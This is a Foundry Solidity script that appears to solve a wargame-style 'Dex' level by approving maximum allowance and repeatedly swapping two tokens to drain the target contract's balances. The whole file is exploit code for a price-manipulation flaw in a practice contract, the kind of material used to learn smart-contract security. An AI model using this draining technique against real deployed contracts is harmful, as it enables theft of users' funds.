// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {BaseLevelScript} from "./BaseLevel.s.sol";
import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface ITarget {
    function token1() external view returns (address);
    function token2() external view returns (address);

    function swap(address from, address to, uint256 amount) external;

    function approve(address spender, uint256 amount) external;

    function balanceOf(address token, address account) external view returns (uint256);
}

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);

    function transfer(address recipient, uint256 amount)
        external
        returns (bool);
    function approve(address spender, uint256 amount) external;
}

contract LevelScript is BaseLevelScript {
    function run() external {
        setUpBase();

        ITarget target = ITarget(INSTANCE);

       
            IERC20 token1 = IERC20(target.token1());
            IERC20 token2 = IERC20(target.token2());
            uint256 maxUint = type(uint256).max;
            console2.log("Initial Balances:");
            console2.log("Token1 balance:", token1.balanceOf(address(INSTANCE)));
            console2.log("Token2 balance:", token2.balanceOf(address(INSTANCE)));

           target.approve(address(target), maxUint);



        while (
            token1.balanceOf(address(INSTANCE)) > 0 &&
            token2.balanceOf(address(INSTANCE)) > 0
        ) {
           uint256 amountToken1 = token1.balanceOf(PLAYER);
uint256 amountToken2 = token2.balanceOf(PLAYER);

            uint256 swapAmountToken1 = (amountToken1 > amountToken2)
                ? (amountToken1 - amountToken2)
                : amountToken1;
            uint256 swapAmountToken2 = (amountToken2 > amountToken1)
                ? (amountToken2 - amountToken1)
                : amountToken2;

            if (swapAmountToken1 > 0) {
               target.swap(address(token1), address(token2), swapAmountToken1);
            }

            if (swapAmountToken2 > 0) {
                target.swap(address(token2), address(token1), swapAmountToken2);
            }
        }

        console2.log("Balances after drain:");
        console2.log("Token1 balance:", token1.balanceOf(address(INSTANCE)));
        console2.log("Token2 balance:", token2.balanceOf(address(INSTANCE)));

        tearDownBase();
    }
}
